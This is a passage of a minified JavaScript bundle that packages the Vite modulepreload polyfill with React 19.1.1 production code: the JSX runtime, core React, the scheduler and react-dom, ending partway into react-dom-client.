(function () {
	const C = document.createElement("link").relList;
	if (C && C.supports && C.supports("modulepreload")) return;
	for (const w of document.querySelectorAll('link[rel="modulepreload"]'))
		h(w);
	new MutationObserver((w) => {
		for (const X of w)
			if (X.type === "childList")
				for (const ll of X.addedNodes)
					ll.tagName === "LINK" &&
						ll.rel === "modulepreload" &&
						h(ll);
	}).observe(document, { childList: !0, subtree: !0 });
	function j(w) {
		const X = {};
		return (
			w.integrity && (X.integrity = w.integrity),
			w.referrerPolicy && (X.referrerPolicy = w.referrerPolicy),
			w.crossOrigin === "use-credentials"
				? (X.credentials = "include")
				: w.crossOrigin === "anonymous"
				? (X.credentials = "omit")
				: (X.credentials = "same-origin"),
			X
		);
	}
	function h(w) {
		if (w.ep) return;
		w.ep = !0;
		const X = j(w);
		fetch(w.href, X);
	}
})();
var Fi = { exports: {} },
	yu = {};
/**
 * @license React
 * react-jsx-runtime.production.js
 *
 * Copyright (c) Meta Platforms, Inc. and affiliates.
 *
 * This source code is licensed under the MIT license found in the
 * LICENSE file in the root directory of this source tree.
 */ var Io;
function _h() {
	if (Io) return yu;
	Io = 1;
	var N = Symbol.for("react.transitional.element"),
		C = Symbol.for("react.fragment");
	function j(h, w, X) {
		var ll = null;
		if (
			(X !== void 0 && (ll = "" + X),
			w.key !== void 0 && (ll = "" + w.key),
			"key" in w)
		) {
			X = {};
			for (var xl in w) xl !== "key" && (X[xl] = w[xl]);
		} else X = w;
		return (
			(w = X.ref),
			{
				$$typeof: N,
				type: h,
				key: ll,
				ref: w !== void 0 ? w : null,
				props: X,
			}
		);
	}
	return (yu.Fragment = C), (yu.jsx = j), (yu.jsxs = j), yu;
}
var Po;
function Dh() {
	return Po || ((Po = 1), (Fi.exports = _h())), Fi.exports;
}
var s = Dh(),
	Ii = { exports: {} },
	Q = {};
/**
 * @license React
 * react.production.js
 *
 * Copyright (c) Meta Platforms, Inc. and affiliates.
 *
 * This source code is licensed under the MIT license found in the
 * LICENSE file in the root directory of this source tree.
 */ var ld;
function Rh() {
	if (ld) return Q;
	ld = 1;
	var N = Symbol.for("react.transitional.element"),
		C = Symbol.for("react.portal"),
		j = Symbol.for("react.fragment"),
		h = Symbol.for("react.strict_mode"),
		w = Symbol.for("react.profiler"),
		X = Symbol.for("react.consumer"),
		ll = Symbol.for("react.context"),
		xl = Symbol.for("react.forward_ref"),
		_ = Symbol.for("react.suspense"),
		T = Symbol.for("react.memo"),
		R = Symbol.for("react.lazy"),
		F = Symbol.iterator;
	function P(r) {
		return r === null || typeof r != "object"
			? null
			: ((r = (F && r[F]) || r["@@iterator"]),
			  typeof r == "function" ? r : null);
	}
	var zl = {
			isMounted: function () {
				return !1;
			},
			enqueueForceUpdate: function () {},
			enqueueReplaceState: function () {},
			enqueueSetState: function () {},
		},
		Al = Object.assign,
		Ll = {};
	function pl(r, E, M) {
		(this.props = r),
			(this.context = E),
			(this.refs = Ll),
			(this.updater = M || zl);
	}
	(pl.prototype.isReactComponent = {}),
		(pl.prototype.setState = function (r, E) {
			if (typeof r != "object" && typeof r != "function" && r != null)
				throw Error(
					"takes an object of state variables to update or a function which returns an object of state variables."
				);
			this.updater.enqueueSetState(this, r, E, "setState");
		}),
		(pl.prototype.forceUpdate = function (r) {
			this.updater.enqueueForceUpdate(this, r, "forceUpdate");
		});
	function de() {}
	de.prototype = pl.prototype;
	function Nt(r, E, M) {
		(this.props = r),
			(this.context = E),
			(this.refs = Ll),
			(this.updater = M || zl);
	}
	var Dl = (Nt.prototype = new de());
	(Dl.constructor = Nt), Al(Dl, pl.prototype), (Dl.isPureReactComponent = !0);
	var ht = Array.isArray,
		k = { H: null, A: null, T: null, S: null, V: null },
		Zl = Object.prototype.hasOwnProperty;
	function Vl(r, E, M, z, U, W) {
		return (
			(M = W.ref),
			{
				$$typeof: N,
				type: r,
				key: E,
				ref: M !== void 0 ? M : null,
				props: W,
			}
		);
	}
	function Kl(r, E) {
		return Vl(r.type, E, void 0, void 0, void 0, r.props);
	}
	function gt(r) {
		return typeof r == "object" && r !== null && r.$$typeof === N;
	}
	function Ue(r) {
		var E = { "=": "=0", ":": "=2" };
		return (
			"$" +
			r.replace(/[=:]/g, function (M) {
				return E[M];
			})
		);
	}
	var jt = /\/+/g;
	function Rl(r, E) {
		return typeof r == "object" && r !== null && r.key != null
			? Ue("" + r.key)
			: E.toString(36);
	}
	function he() {}
	function me(r) {
		switch (r.status) {
			case "fulfilled":
				return r.value;
			case "rejected":
				throw r.reason;
			default:
				switch (
					(typeof r.status == "string"
						? r.then(he, he)
						: ((r.status = "pending"),
						  r.then(
								function (E) {
									r.status === "pending" &&
										((r.status = "fulfilled"),
										(r.value = E));
								},
								function (E) {
									r.status === "pending" &&
										((r.status = "rejected"),
										(r.reason = E));
								}
						  )),
					r.status)
				) {
					case "fulfilled":
						return r.value;
					case "rejected":
						throw r.reason;
				}
		}
		throw r;
	}
	function Ul(r, E, M, z, U) {
		var W = typeof r;
		(W === "undefined" || W === "boolean") && (r = null);
		var G = !1;
		if (r === null) G = !0;
		else
			switch (W) {
				case "bigint":
				case "string":
				case "number":
					G = !0;
					break;
				case "object":
					switch (r.$$typeof) {
						case N:
						case C:
							G = !0;
							break;
						case R:
							return (G = r._init), Ul(G(r._payload), E, M, z, U);
					}
			}
		if (G)
			return (
				(U = U(r)),
				(G = z === "" ? "." + Rl(r, 0) : z),
				ht(U)
					? ((M = ""),
					  G != null && (M = G.replace(jt, "$&/") + "/"),
					  Ul(U, E, M, "", function (Xt) {
							return Xt;
					  }))
					: U != null &&
					  (gt(U) &&
							(U = Kl(
								U,
								M +
									(U.key == null || (r && r.key === U.key)
										? ""
										: ("" + U.key).replace(jt, "$&/") +
										  "/") +
									G
							)),
					  E.push(U)),
				1
			);
		G = 0;
		var Jl = z === "" ? "." : z + ":";
		if (ht(r))
			for (var sl = 0; sl < r.length; sl++)
				(z = r[sl]), (W = Jl + Rl(z, sl)), (G += Ul(z, E, M, W, U));
		else if (((sl = P(r)), typeof sl == "function"))
			for (r = sl.call(r), sl = 0; !(z = r.next()).done; )
				(z = z.value), (W = Jl + Rl(z, sl++)), (G += Ul(z, E, M, W, U));
		else if (W === "object") {
			if (typeof r.then == "function") return Ul(me(r), E, M, z, U);
			throw (
				((E = String(r)),
				Error(
					"Objects are not valid as a React child (found: " +
						(E === "[object Object]"
							? "object with keys {" +
							  Object.keys(r).join(", ") +
							  "}"
							: E) +
						"). If you meant to render a collection of children, use an array instead."
				))
			);
		}
		return G;
	}
	function b(r, E, M) {
		if (r == null) return r;
		var z = [],
			U = 0;
		return (
			Ul(r, z, "", "", function (W) {
				return E.call(M, W, U++);
			}),
			z
		);
	}
	function A(r) {
		if (r._status === -1) {
			var E = r._result;
			(E = E()),
				E.then(
					function (M) {
						(r._status === 0 || r._status === -1) &&
							((r._status = 1), (r._result = M));
					},
					function (M) {
						(r._status === 0 || r._status === -1) &&
							((r._status = 2), (r._result = M));
					}
				),
				r._status === -1 && ((r._status = 0), (r._result = E));
		}
		if (r._status === 1) return r._result.default;
		throw r._result;
	}
	var B =
		typeof reportError == "function"
			? reportError
			: function (r) {
					if (
						typeof window == "object" &&
						typeof window.ErrorEvent == "function"
					) {
						var E = new window.ErrorEvent("error", {
							bubbles: !0,
							cancelable: !0,
							message:
								typeof r == "object" &&
								r !== null &&
								typeof r.message == "string"
									? String(r.message)
									: String(r),
							error: r,
						});
						if (!window.dispatchEvent(E)) return;
					} else if (
						typeof process == "object" &&
						typeof process.emit == "function"
					) {
						process.emit("uncaughtException", r);
						return;
					}
					console.error(r);
			  };
	function cl() {}
	return (
		(Q.Children = {
			map: b,
			forEach: function (r, E, M) {
				b(
					r,
					function () {
						E.apply(this, arguments);
					},
					M
				);
			},
			count: function (r) {
				var E = 0;
				return (
					b(r, function () {
						E++;
					}),
					E
				);
			},
			toArray: function (r) {
				return (
					b(r, function (E) {
						return E;
					}) || []
				);
			},
			only: function (r) {
				if (!gt(r))
					throw Error(
						"React.Children.only expected to receive a single React element child."
					);
				return r;
			},
		}),
		(Q.Component = pl),
		(Q.Fragment = j),
		(Q.Profiler = w),
		(Q.PureComponent = Nt),
		(Q.StrictMode = h),
		(Q.Suspense = _),
		(Q.__CLIENT_INTERNALS_DO_NOT_USE_OR_WARN_USERS_THEY_CANNOT_UPGRADE = k),
		(Q.__COMPILER_RUNTIME = {
			__proto__: null,
			c: function (r) {
				return k.H.useMemoCache(r);
			},
		}),
		(Q.cache = function (r) {
			return function () {
				return r.apply(null, arguments);
			};
		}),
		(Q.cloneElement = function (r, E, M) {
			if (r == null)
				throw Error(
					"The argument must be a React element, but you passed " +
						r +
						"."
				);
			var z = Al({}, r.props),
				U = r.key,
				W = void 0;
			if (E != null)
				for (G in (E.ref !== void 0 && (W = void 0),
				E.key !== void 0 && (U = "" + E.key),
				E))
					!Zl.call(E, G) ||
						G === "key" ||
						G === "__self" ||
						G === "__source" ||
						(G === "ref" && E.ref === void 0) ||
						(z[G] = E[G]);
			var G = arguments.length - 2;
			if (G === 1) z.children = M;
			else if (1 < G) {
				for (var Jl = Array(G), sl = 0; sl < G; sl++)
					Jl[sl] = arguments[sl + 2];
				z.children = Jl;
			}
			return Vl(r.type, U, void 0, void 0, W, z);
		}),
		(Q.createContext = function (r) {
			return (
				(r = {
					$$typeof: ll,
					_currentValue: r,
					_currentValue2: r,
					_threadCount: 0,
					Provider: null,
					Consumer: null,
				}),
				(r.Provider = r),
				(r.Consumer = { $$typeof: X, _context: r }),
				r
			);
		}),
		(Q.createElement = function (r, E, M) {
			var z,
				U = {},
				W = null;
			if (E != null)
				for (z in (E.key !== void 0 && (W = "" + E.key), E))
					Zl.call(E, z) &&
						z !== "key" &&
						z !== "__self" &&
						z !== "__source" &&
						(U[z] = E[z]);
			var G = arguments.length - 2;
			if (G === 1) U.children = M;
			else if (1 < G) {
				for (var Jl = Array(G), sl = 0; sl < G; sl++)
					Jl[sl] = arguments[sl + 2];
				U.children = Jl;
			}
			if (r && r.defaultProps)
				for (z in ((G = r.defaultProps), G))
					U[z] === void 0 && (U[z] = G[z]);
			return Vl(r, W, void 0, void 0, null, U);
		}),
		(Q.createRef = function () {
			return { current: null };
		}),
		(Q.forwardRef = function (r) {
			return { $$typeof: xl, render: r };
		}),
		(Q.isValidElement = gt),
		(Q.lazy = function (r) {
			return {
				$$typeof: R,
				_payload: { _status: -1, _result: r },
				_init: A,
			};
		}),
		(Q.memo = function (r, E) {
			return { $$typeof: T, type: r, compare: E === void 0 ? null : E };
		}),
		(Q.startTransition = function (r) {
			var E = k.T,
				M = {};
			k.T = M;
			try {
				var z = r(),
					U = k.S;
				U !== null && U(M, z),
					typeof z == "object" &&
						z !== null &&
						typeof z.then == "function" &&
						z.then(cl, B);
			} catch (W) {
				B(W);
			} finally {
				k.T = E;
			}
		}),
		(Q.unstable_useCacheRefresh = function () {
			return k.H.useCacheRefresh();
		}),
		(Q.use = function (r) {
			return k.H.use(r);
		}),
		(Q.useActionState = function (r, E, M) {
			return k.H.useActionState(r, E, M);
		}),
		(Q.useCallback = function (r, E) {
			return k.H.useCallback(r, E);
		}),
		(Q.useContext = function (r) {
			return k.H.useContext(r);
		}),
		(Q.useDebugValue = function () {}),
		(Q.useDeferredValue = function (r, E) {
			return k.H.useDeferredValue(r, E);
		}),
		(Q.useEffect = function (r, E, M) {
			var z = k.H;
			if (typeof M == "function")
				throw Error(
					"useEffect CRUD overload is not enabled in this build of React."
				);
			return z.useEffect(r, E);
		}),
		(Q.useId = function () {
			return k.H.useId();
		}),
		(Q.useImperativeHandle = function (r, E, M) {
			return k.H.useImperativeHandle(r, E, M);
		}),
		(Q.useInsertionEffect = function (r, E) {
			return k.H.useInsertionEffect(r, E);
		}),
		(Q.useLayoutEffect = function (r, E) {
			return k.H.useLayoutEffect(r, E);
		}),
		(Q.useMemo = function (r, E) {
			return k.H.useMemo(r, E);
		}),
		(Q.useOptimistic = function (r, E) {
			return k.H.useOptimistic(r, E);
		}),
		(Q.useReducer = function (r, E, M) {
			return k.H.useReducer(r, E, M);
		}),
		(Q.useRef = function (r) {
			return k.H.useRef(r);
		}),
		(Q.useState = function (r) {
			return k.H.useState(r);
		}),
		(Q.useSyncExternalStore = function (r, E, M) {
			return k.H.useSyncExternalStore(r, E, M);
		}),
		(Q.useTransition = function () {
			return k.H.useTransition();
		}),
		(Q.version = "19.1.1"),
		Q
	);
}
var td;
function af() {
	return td || ((td = 1), (Ii.exports = Rh())), Ii.exports;
}
var at = af(),
	Pi = { exports: {} },
	gu = {},
	lf = { exports: {} },
	tf = {};
/**
 * @license React
 * scheduler.production.js
 *
 * Copyright (c) Meta Platforms, Inc. and affiliates.
 *
 * This source code is licensed under the MIT license found in the
 * LICENSE file in the root directory of this source tree.
 */ var ed;
function Uh() {
	return (
		ed ||
			((ed = 1),
			(function (N) {
				function C(b, A) {
					var B = b.length;
					b.push(A);
					l: for (; 0 < B; ) {
						var cl = (B - 1) >>> 1,
							r = b[cl];
						if (0 < w(r, A)) (b[cl] = A), (b[B] = r), (B = cl);
						else break l;
					}
				}
				function j(b) {
					return b.length === 0 ? null : b[0];
				}
				function h(b) {
					if (b.length === 0) return null;
					var A = b[0],
						B = b.pop();
					if (B !== A) {
						b[0] = B;
						l: for (
							var cl = 0, r = b.length, E = r >>> 1;
							cl < E;

						) {
							var M = 2 * (cl + 1) - 1,
								z = b[M],
								U = M + 1,
								W = b[U];
							if (0 > w(z, B))
								U < r && 0 > w(W, z)
									? ((b[cl] = W), (b[U] = B), (cl = U))
									: ((b[cl] = z), (b[M] = B), (cl = M));
							else if (U < r && 0 > w(W, B))
								(b[cl] = W), (b[U] = B), (cl = U);
							else break l;
						}
					}
					return A;
				}
				function w(b, A) {
					var B = b.sortIndex - A.sortIndex;
					return B !== 0 ? B : b.id - A.id;
				}
				if (
					((N.unstable_now = void 0),
					typeof performance == "object" &&
						typeof performance.now == "function")
				) {
					var X = performance;
					N.unstable_now = function () {
						return X.now();
					};
				} else {
					var ll = Date,
						xl = ll.now();
					N.unstable_now = function () {
						return ll.now() - xl;
					};
				}
				var _ = [],
					T = [],
					R = 1,
					F = null,
					P = 3,
					zl = !1,
					Al = !1,
					Ll = !1,
					pl = !1,
					de = typeof setTimeout == "function" ? setTimeout : null,
					Nt =
						typeof clearTimeout == "function" ? clearTimeout : null,
					Dl = typeof setImmediate < "u" ? setImmediate : null;
				function ht(b) {
					for (var A = j(T); A !== null; ) {
						if (A.callback === null) h(T);
						else if (A.startTime <= b)
							h(T), (A.sortIndex = A.expirationTime), C(_, A);
						else break;
						A = j(T);
					}
				}
				function k(b) {
					if (((Ll = !1), ht(b), !Al))
						if (j(_) !== null) (Al = !0), Zl || ((Zl = !0), Rl());
						else {
							var A = j(T);
							A !== null && Ul(k, A.startTime - b);
						}
				}
				var Zl = !1,
					Vl = -1,
					Kl = 5,
					gt = -1;
				function Ue() {
					return pl ? !0 : !(N.unstable_now() - gt < Kl);
				}
				function jt() {
					if (((pl = !1), Zl)) {
						var b = N.unstable_now();
						gt = b;
						var A = !0;
						try {
							l: {
								(Al = !1),
									Ll && ((Ll = !1), Nt(Vl), (Vl = -1)),
									(zl = !0);
								var B = P;
								try {
									t: {
										for (
											ht(b), F = j(_);
											F !== null &&
											!(F.expirationTime > b && Ue());

										) {
											var cl = F.callback;
											if (typeof cl == "function") {
												(F.callback = null),
													(P = F.priorityLevel);
												var r = cl(
													F.expirationTime <= b
												);
												if (
													((b = N.unstable_now()),
													typeof r == "function")
												) {
													(F.callback = r),
														ht(b),
														(A = !0);
													break t;
												}
												F === j(_) && h(_), ht(b);
											} else h(_);
											F = j(_);
										}
										if (F !== null) A = !0;
										else {
											var E = j(T);
											E !== null &&
												Ul(k, E.startTime - b),
												(A = !1);
										}
									}
									break l;
								} finally {
									(F = null), (P = B), (zl = !1);
								}
								A = void 0;
							}
						} finally {
							A ? Rl() : (Zl = !1);
						}
					}
				}
				var Rl;
				if (typeof Dl == "function")
					Rl = function () {
						Dl(jt);
					};
				else if (typeof MessageChannel < "u") {
					var he = new MessageChannel(),
						me = he.port2;
					(he.port1.onmessage = jt),
						(Rl = function () {
							me.postMessage(null);
						});
				} else
					Rl = function () {
						de(jt, 0);
					};
				function Ul(b, A) {
					Vl = de(function () {
						b(N.unstable_now());
					}, A);
				}
				(N.unstable_IdlePriority = 5),
					(N.unstable_ImmediatePriority = 1),
					(N.unstable_LowPriority = 4),
					(N.unstable_NormalPriority = 3),
					(N.unstable_Profiling = null),
					(N.unstable_UserBlockingPriority = 2),
					(N.unstable_cancelCallback = function (b) {
						b.callback = null;
					}),
					(N.unstable_forceFrameRate = function (b) {
						0 > b || 125 < b
							? console.error(
									"forceFrameRate takes a positive int between 0 and 125, forcing frame rates higher than 125 fps is not supported"
							  )
							: (Kl = 0 < b ? Math.floor(1e3 / b) : 5);
					}),
					(N.unstable_getCurrentPriorityLevel = function () {
						return P;
					}),
					(N.unstable_next = function (b) {
						switch (P) {
							case 1:
							case 2:
							case 3:
								var A = 3;
								break;
							default:
								A = P;
						}
						var B = P;
						P = A;
						try {
							return b();
						} finally {
							P = B;
						}
					}),
					(N.unstable_requestPaint = function () {
						pl = !0;
					}),
					(N.unstable_runWithPriority = function (b, A) {
						switch (b) {
							case 1:
							case 2:
							case 3:
							case 4:
							case 5:
								break;
							default:
								b = 3;
						}
						var B = P;
						P = b;
						try {
							return A();
						} finally {
							P = B;
						}
					}),
					(N.unstable_scheduleCallback = function (b, A, B) {
						var cl = N.unstable_now();
						switch (
							(typeof B == "object" && B !== null
								? ((B = B.delay),
								  (B =
										typeof B == "number" && 0 < B
											? cl + B
											: cl))
								: (B = cl),
							b)
						) {
							case 1:
								var r = -1;
								break;
							case 2:
								r = 250;
								break;
							case 5:
								r = 1073741823;
								break;
							case 4:
								r = 1e4;
								break;
							default:
								r = 5e3;
						}
						return (
							(r = B + r),
							(b = {
								id: R++,
								callback: A,
								priorityLevel: b,
								startTime: B,
								expirationTime: r,
								sortIndex: -1,
							}),
							B > cl
								? ((b.sortIndex = B),
								  C(T, b),
								  j(_) === null &&
										b === j(T) &&
										(Ll ? (Nt(Vl), (Vl = -1)) : (Ll = !0),
										Ul(k, B - cl)))
								: ((b.sortIndex = r),
								  C(_, b),
								  Al ||
										zl ||
										((Al = !0), Zl || ((Zl = !0), Rl()))),
							b
						);
					}),
					(N.unstable_shouldYield = Ue),
					(N.unstable_wrapCallback = function (b) {
						var A = P;
						return function () {
							var B = P;
							P = A;
							try {
								return b.apply(this, arguments);
							} finally {
								P = B;
							}
						};
					});
			})(tf)),
		tf
	);
}
var ad;
function Hh() {
	return ad || ((ad = 1), (lf.exports = Uh())), lf.exports;
}
var ef = { exports: {} },
	ql = {};
/**
 * @license React
 * react-dom.production.js
 *
 * Copyright (c) Meta Platforms, Inc. and affiliates.
 *
 * This source code is licensed under the MIT license found in the
 * LICENSE file in the root directory of this source tree.
 */ var ud;
function Ch() {
	if (ud) return ql;
	ud = 1;
	var N = af();
	function C(_) {
		var T = "https://react.dev/errors/" + _;
		if (1 < arguments.length) {
			T += "?args[]=" + encodeURIComponent(arguments[1]);
			for (var R = 2; R < arguments.length; R++)
				T += "&args[]=" + encodeURIComponent(arguments[R]);
		}
		return (
			"Minified React error #" +
			_ +
			"; visit " +
			T +
			" for the full message or use the non-minified dev environment for full errors and additional helpful warnings."
		);
	}
	function j() {}
	var h = {
			d: {
				f: j,
				r: function () {
					throw Error(C(522));
				},
				D: j,
				C: j,
				L: j,
				m: j,
				X: j,
				S: j,
				M: j,
			},
			p: 0,
			findDOMNode: null,
		},
		w = Symbol.for("react.portal");
	function X(_, T, R) {
		var F =
			3 < arguments.length && arguments[3] !== void 0
				? arguments[3]
				: null;
		return {
			$$typeof: w,
			key: F == null ? null : "" + F,
			children: _,
			containerInfo: T,
			implementation: R,
		};
	}
	var ll = N.__CLIENT_INTERNALS_DO_NOT_USE_OR_WARN_USERS_THEY_CANNOT_UPGRADE;
	function xl(_, T) {
		if (_ === "font") return "";
		if (typeof T == "string") return T === "use-credentials" ? T : "";
	}
	return (
		(ql.__DOM_INTERNALS_DO_NOT_USE_OR_WARN_USERS_THEY_CANNOT_UPGRADE = h),
		(ql.createPortal = function (_, T) {
			var R =
				2 < arguments.length && arguments[2] !== void 0
					? arguments[2]
					: null;
			if (
				!T ||
				(T.nodeType !== 1 && T.nodeType !== 9 && T.nodeType !== 11)
			)
				throw Error(C(299));
			return X(_, T, null, R);
		}),
		(ql.flushSync = function (_) {
			var T = ll.T,
				R = h.p;
			try {
				if (((ll.T = null), (h.p = 2), _)) return _();
			} finally {
				(ll.T = T), (h.p = R), h.d.f();
			}
		}),
		(ql.preconnect = function (_, T) {
			typeof _ == "string" &&
				(T
					? ((T = T.crossOrigin),
					  (T =
							typeof T == "string"
								? T === "use-credentials"
									? T
									: ""
								: void 0))
					: (T = null),
				h.d.C(_, T));
		}),
		(ql.prefetchDNS = function (_) {
			typeof _ == "string" && h.d.D(_);
		}),
		(ql.preinit = function (_, T) {
			if (typeof _ == "string" && T && typeof T.as == "string") {
				var R = T.as,
					F = xl(R, T.crossOrigin),
					P = typeof T.integrity == "string" ? T.integrity : void 0,
					zl =
						typeof T.fetchPriority == "string"
							? T.fetchPriority
							: void 0;
				R === "style"
					? h.d.S(
							_,
							typeof T.precedence == "string"
								? T.precedence
								: void 0,
							{ crossOrigin: F, integrity: P, fetchPriority: zl }
					  )
					: R === "script" &&
					  h.d.X(_, {
							crossOrigin: F,
							integrity: P,
							fetchPriority: zl,
							nonce:
								typeof T.nonce == "string" ? T.nonce : void 0,
					  });
			}
		}),
		(ql.preinitModule = function (_, T) {
			if (typeof _ == "string")
				if (typeof T == "object" && T !== null) {
					if (T.as == null || T.as === "script") {
						var R = xl(T.as, T.crossOrigin);
						h.d.M(_, {
							crossOrigin: R,
							integrity:
								typeof T.integrity == "string"
									? T.integrity
									: void 0,
							nonce:
								typeof T.nonce == "string" ? T.nonce : void 0,
						});
					}
				} else T == null && h.d.M(_);
		}),
		(ql.preload = function (_, T) {
			if (
				typeof _ == "string" &&
				typeof T == "object" &&
				T !== null &&
				typeof T.as == "string"
			) {
				var R = T.as,
					F = xl(R, T.crossOrigin);
				h.d.L(_, R, {
					crossOrigin: F,
					integrity:
						typeof T.integrity == "string" ? T.integrity : void 0,
					nonce: typeof T.nonce == "string" ? T.nonce : void 0,
					type: typeof T.type == "string" ? T.type : void 0,
					fetchPriority:
						typeof T.fetchPriority == "string"
							? T.fetchPriority
							: void 0,
					referrerPolicy:
						typeof T.referrerPolicy == "string"
							? T.referrerPolicy
							: void 0,
					imageSrcSet:
						typeof T.imageSrcSet == "string"
							? T.imageSrcSet
							: void 0,
					imageSizes:
						typeof T.imageSizes == "string" ? T.imageSizes : void 0,
					media: typeof T.media == "string" ? T.media : void 0,
				});
			}
		}),
		(ql.preloadModule = function (_, T) {
			if (typeof _ == "string")
				if (T) {
					var R = xl(T.as, T.crossOrigin);
					h.d.m(_, {
						as:
							typeof T.as == "string" && T.as !== "script"
								? T.as
								: void 0,
						crossOrigin: R,
						integrity:
							typeof T.integrity == "string"
								? T.integrity
								: void 0,
					});
				} else h.d.m(_);
		}),
		(ql.requestFormReset = function (_) {
			h.d.r(_);
		}),
		(ql.unstable_batchedUpdates = function (_, T) {
			return _(T);
		}),
		(ql.useFormState = function (_, T, R) {
			return ll.H.useFormState(_, T, R);
		}),
		(ql.useFormStatus = function () {
			return ll.H.useHostTransitionStatus();
		}),
		(ql.version = "19.1.1"),
		ql
	);
}
var nd;
function qh() {
	if (nd) return ef.exports;
	nd = 1;
	function N() {
		if (
			!(
				typeof __REACT_DEVTOOLS_GLOBAL_HOOK__ > "u" ||
				typeof __REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE != "function"
			)
		)
			try {
				__REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE(N);
			} catch (C) {
				console.error(C);
			}
	}
	return N(), (ef.exports = Ch()), ef.exports;
}
/**
 * @license React
 * react-dom-client.production.js
 *
 * Copyright (c) Meta Platforms, Inc. and affiliates.
 *
 * This source code is licensed under the MIT license found in the
 * LICENSE file in the root directory of this source tree.
 */ var cd;
function Bh() {
	if (cd) return gu;
	cd = 1;
	var N = Hh(),
		C = af(),
		j = qh();
	function h(l) {
		var t = "https://react.dev/errors/" + l;
		if (1 < arguments.length) {
			t += "?args[]=" + encodeURIComponent(arguments[1]);
			for (var e = 2; e < arguments.length; e++)
				t += "&args[]=" + encodeURIComponent(arguments[e]);
		}
		return (
			"Minified React error #" +
			l +
			"; visit " +
			t +
			" for the full message or use the non-minified dev environment for full errors and additional helpful warnings."
		);
	}
	function w(l) {
		return !(
			!l ||
			(l.nodeType !== 1 && l.nodeType !== 9 && l.nodeType !== 11)
		);
	}
	function X(l) {
		var t = l,
			e = l;
		if (l.alternate) for (; t.return; ) t = t.return;
		else {
			l = t;
			do
				(t = l),
					(t.flags & 4098) !== 0 && (e = t.return),
					(l = t.return);
			while (l);
		}
		return t.tag === 3 ? e : null;
	}
	function ll(l) {
		if (l.tag === 13) {
			var t = l.memoizedState;
			if (
				(t === null &&
					((l = l.alternate), l !== null && (t = l.memoizedState)),
				t !== null)
			)
				return t.dehydrated;
		}
		return null;
	}
	function xl(l) {
		if (X(l) !== l) throw Error(h(188));
	}
	function _(l) {
		var t = l.alternate;
		if (!t) {
			if (((t = X(l)), t === null)) throw Error(h(188));
			return t !== l ? null : l;
		}
		for (var e = l, a = t; ; ) {
			var u = e.return;
			if (u === null) break;
			var n = u.alternate;
			if (n === null) {
				if (((a = u.return), a !== null)) {
					e = a;
					continue;
				}
				break;
			}
			if (u.child === n.child) {
				for (n = u.child; n; ) {
					if (n === e) return xl(u), l;
					if (n === a) return xl(u), t;
					n = n.sibling;
				}
				throw Error(h(188));
			}
			if (e.return !== a.return) (e = u), (a = n);
			else {
				for (var c = !1, i = u.child; i; ) {
					if (i === e) {
						(c = !0), (e = u), (a = n);
						break;
					}
					if (i === a) {
						(c = !0), (a = u), (e = n);
						break;
					}
					i = i.sibling;
				}
				if (!c) {
					for (i = n.child; i; ) {
						if (i === e) {
							(c = !0), (e = n), (a = u);
							break;
						}
						if (i === a) {
							(c = !0), (a = n), (e = u);
							break;
						}
						i = i.sibling;
					}
					if (!c) throw Error(h(189));
				}
			}
			if (e.alternate !== a) throw Error(h(190));
		}
		if (e.tag !== 3) throw Error(h(188));
		return e.stateNode.current === e ? l : t;
	}
	function T(l) {
		var t = l.tag;
		if (t === 5 || t === 26 || t === 27 || t === 6) return l;
		for (l = l.child; l !== null; ) {
			if (((t = T(l)), t !== null)) return t;
			l = l.sibling;
		}
		return null;
	}
	var R = Object.assign,
		F = Symbol.for("react.element"),
		P = Symbol.for("react.transitional.element"),
		zl = Symbol.for("react.portal"),
		Al = Symbol.for("react.fragment"),
		Ll = Symbol.for("react.strict_mode"),
		pl = Symbol.for("react.profiler"),
		de = Symbol.for("react.provider"),
		Nt = Symbol.for("react.consumer"),
		Dl = Symbol.for("react.context"),
		ht = Symbol.for("react.forward_ref"),
		k = Symbol.for("react.suspense"),
		Zl = Symbol.for("react.suspense_list"),
		Vl = Symbol.for("react.memo"),
		Kl = Symbol.for("react.lazy"),
		gt = Symbol.for("react.activity"),
		Ue = Symbol.for("react.memo_cache_sentinel"),
		jt = Symbol.iterator;
	function Rl(l) {
		return l === null || typeof l != "object"
			? null
			: ((l = (jt && l[jt]) || l["@@iterator"]),
			  typeof l == "function" ? l : null);
	}
	var he = Symbol.for("react.client.reference");
	function me(l) {
		if (l == null) return null;
		if (typeof l == "function")
			return l.$$typeof === he ? null : l.displayName || l.name || null;
		if (typeof l == "string") return l;
		switch (l) {
			case Al:
				return "Fragment";
			case pl:
				return "Profiler";
			case Ll:
				return "StrictMode";
			case k:
				return "Suspense";
			case Zl:
				return "SuspenseList";
			case gt:
				return "Activity";
		}
		if (typeof l == "object")
			switch (l.$$typeof) {
				case zl:
					return "Portal";
				case Dl:
					return (l.displayName || "Context") + ".Provider";
				case Nt:
					return (l._context.displayName || "Context") + ".Consumer";
				case ht:
					var t = l.render;
					return (
						(l = l.displayName),
						l ||
							((l = t.displayName || t.name || ""),
							(l =
								l !== ""
									? "ForwardRef(" + l + ")"
									: "ForwardRef")),
						l
					);
				case Vl:
					return (
						(t = l.displayName || null),
						t !== null ? t : me(l.type) || "Memo"
					);
				case Kl:
					(t = l._payload), (l = l._init);
					try {
						return me(l(t));
					} catch {}
			}
		return null;
	}
	var Ul = Array.isArray,
		b = C.__CLIENT_INTERNALS_DO_NOT_USE_OR_WARN_USERS_THEY_CANNOT_UPGRADE,
		A = j.__DOM_INTERNALS_DO_NOT_USE_OR_WARN_USERS_THEY_CANNOT_UPGRADE,
		B = { pending: !1, data: null, method: null, action: null },
		cl = [],
		r = -1;
	function E(l) {
		return { current: l };
	}
	function M(l) {
		0 > r || ((l.current = cl[r]), (cl[r] = null), r--);
	}
	function z(l, t) {
		r++, (cl[r] = l.current), (l.current = t);
	}
	var U = E(null),
		W = E(null),
		G = E(null),
		Jl = E(null);
	function sl(l, t) {
		switch ((z(G, t), z(W, l), z(U, null), t.nodeType)) {
			case 9:
			case 11:
				l = (l = t.documentElement) && (l = l.namespaceURI) ? zo(l) : 0;
				break;
			default:
				if (((l = t.tagName), (t = t.namespaceURI)))
					(t = zo(t)), (l = Ao(t, l));
				else
					switch (l) {
						case "svg":
							l = 1;
							break;
						case "math":
							l = 2;
							break;
						default:
							l = 0;
					}
		}
		M(U), z(U, l);
	}
	function Xt() {
		M(U), M(W), M(G);
	}
	function qn(l) {
		l.memoizedState !== null && z(Jl, l);
		var t = U.current,
			e = Ao(t, l.type);
